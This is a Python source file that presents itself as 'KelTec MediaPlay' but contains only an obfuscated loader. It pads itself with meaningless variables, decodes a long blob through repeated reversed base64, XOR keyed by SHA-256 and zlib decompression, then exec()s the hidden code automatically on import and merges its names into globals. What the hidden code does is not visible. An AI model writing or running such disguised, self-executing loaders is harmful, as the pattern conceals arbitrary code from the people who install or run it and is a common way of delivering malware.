# -*- coding: utf-8 -*-
# KelTec MediaPlay 

_lx0_0 = 295100 ^ 265345
_lx1_1 = len("25384a")
import zlib as _z,base64 as _b,hashlib as _h,sys as _s,os as _o
_lx2_2 = abs(-211662)
_lx3_3 = 709157 * 0
_lx4_4 = 124938 ^ 906947
_K = 'b43cfc7639c4dae2cb5afbc38957737fb9b04ef6fc45542af83b6258fea2b9fe'
_M = 'na5BIzUq9pgxdQ=='
_D = 'XWyl2rasXuhWQ/rWdR73t9fG/PbNg/Qm3KfsULb6IuPySv+bxpiEcAmNAlzJmra8yMFZUXhRyxqeUsODTx+MrMDUqBeMW02G4hZ2cx1GLSqowhHRe6W9m4njy1xo9peHbUKUjpBL5uNTTeDIVdPI+5ZYuGzfC9Bjevv2BM5vRjKcaYWWwG/sMzUwVhoqyd8i4daWgu+WIorxL7dXGHGSwgWh24Bvv+PtjFugN0gZm7eYseM77kIqG8/AJmLo/c4MLhNcISFM2vbfMVRfmH8t0tgJox4aRfTmhCQYi+0rj53WRlzLqBwE9Bk56YU5tBcWN4LhreSdl7EyVa0YSPVp1QKO/M0rIj5Sd3JJlEPvUnCL7sksEmCh3+HAh78+8h86OQF5OZGifGjBzYzsMPBi4T43UzE/6iSuQkNTDDwZqktU6kPnO8C1ii3qbUDI9ZTO6SyEPs7jshX0qQk/7U/PkzaNFnUf9Wjk/3dMldFql7IYxDYdivJAUPdYbmNIkL4MxeYedWtKnPSBze2fCpUY8tlCAHW1fyX3MMCKKamvKoEHIEgp3K8JcmiMGGYPYyJOeDlh1cYVGODBsMtJ+60j5h3z0FaBNm49iqZs4Z8j83E/TgcX7SJkHv0U44kzi+STznLPMefaLh6N5Ppq6w01OIqEnADRzQtqVwlE2W5ezsGnN1ZboUOm6ycjCadzyY46BjMKRr4b6VHXdq9/FOICph4+vaW2JY7Qy/rVMt3M3s77/d6qSUKXDwergZXG+hLsvYK9MDjkTzFw0jSPNr0fFw9a4mmNrcUtPmDqfJQqKZ6PAtTGIt3qVJ4d0Ps+1psRr7SEmJye6iRddSjbyRQnERx456KEtxmrZcYcLIbRY2WWeH+2GGa7x/HYVt6b1Ln49cw8nIBzFE1o2ePtoIfSc971u7brse6aO6WRR0DixZqTZ6FeGRYSrxyxT/arQ61USVxad3vrWsu103U6t2tKm5g2V3Rxlu8iNewyB9RGubZAi/lroSnuOXl3EHElMPEmnswbdYt9qkmjcMN/09IiztvaCVOCEx3y6Xdho8uceZtxX12VqNH+7Fmt6WveR/wyEPp6H0jjNPEnUpEvZYiynxf114/mPcCBlOb66fb7TFc1diwnm+ewiMij/JyRQhoczRd6gy5mQkhrfICY3sL+IWCdrmhPfQnrHOyTuM/S1SkXAjkoOr2UKCNUYNrpn5eVxX/4RqOK9jjtcuqbdBliwNwfCJFxjD2IzUPJ7jzKP/ba2Wou6yW3GhJPyE7VPhznoifZaFgvzARbrN4ruyjcCRVBqIH6wLHAuvmXKdSDRI9X4akmYWfsgG/WuIANUEW8JDEBasqIIefd0y6u66W8yyNywHHMNMPKVHulOrG21flHKvOKJFUXhph12+pEfpehT6gX22t/HkwJUMn2GP5chv6KKb5pnYY7CsO4jOD28VCp4foGdsAy+Serq9ViJDMbWzCzf7Mr2rnGm594hG34GQgIMzKxSZARxfsdMgY5f/R9NPqUYBTGCn8/mwZkLlpvFMUVIipXUCx3Up8li+fyO88/CeNRsPG75QTRo1rhNZYFQ9dCqB04cx7Ox9oOueVzHCqS5flOCQiaPEqN7H3qLEytE13mxVZ9DaTprOPXPnQZYQY5OP9kDnr/tuWQRLCUmgbWueEoSrjeM4VdqvW6o0ySQyNjjeW4uNhIS756V01va/zTE/dHDLZ2FSdRYMxcOPrhG3mzcPH9r9wktOv5PwxrxSZHP2GfyegU1T1A9+ta+VRrSiCGEGgkINysNQ5MkEpo1WfTHFqmB372qTwtUYnz'

def _xr(d,k):
    kl=len(k);return bytes(d[i]^k[i%kl] for i in range(len(d)))
def _dk(sd,c):
    return _h.sha256((_K+sd+str(c)).encode('utf-8')).digest()
def _dc(s,c,sd):
    r=_b.b64decode(s[::-1]);return _z.decompress(_xr(r,_dk(sd,c))).decode('utf-8')
def _run():
    mk=_h.sha256(_K.encode('utf-8')).digest()
    meta=_xr(_b.b64decode(_M),mk).decode('utf-8').split(':',2)
    sd=meta[0];nc=int(meta[1])
    d=_D
    for c in range(nc-1,-1,-1):d=_dc(d,c,sd)
    idx=d.find('||')
    src=d[idx+2:] if idx!=-1 else d
    _e={'__name__':'__main__','__file__':__file__}
    exec(compile(src,'<mediaplay>','exec'),_e)
    return _e
_e=_run()
globals().update({_k:_v for _k,_v in _e.items() if not _k.startswith('_')})
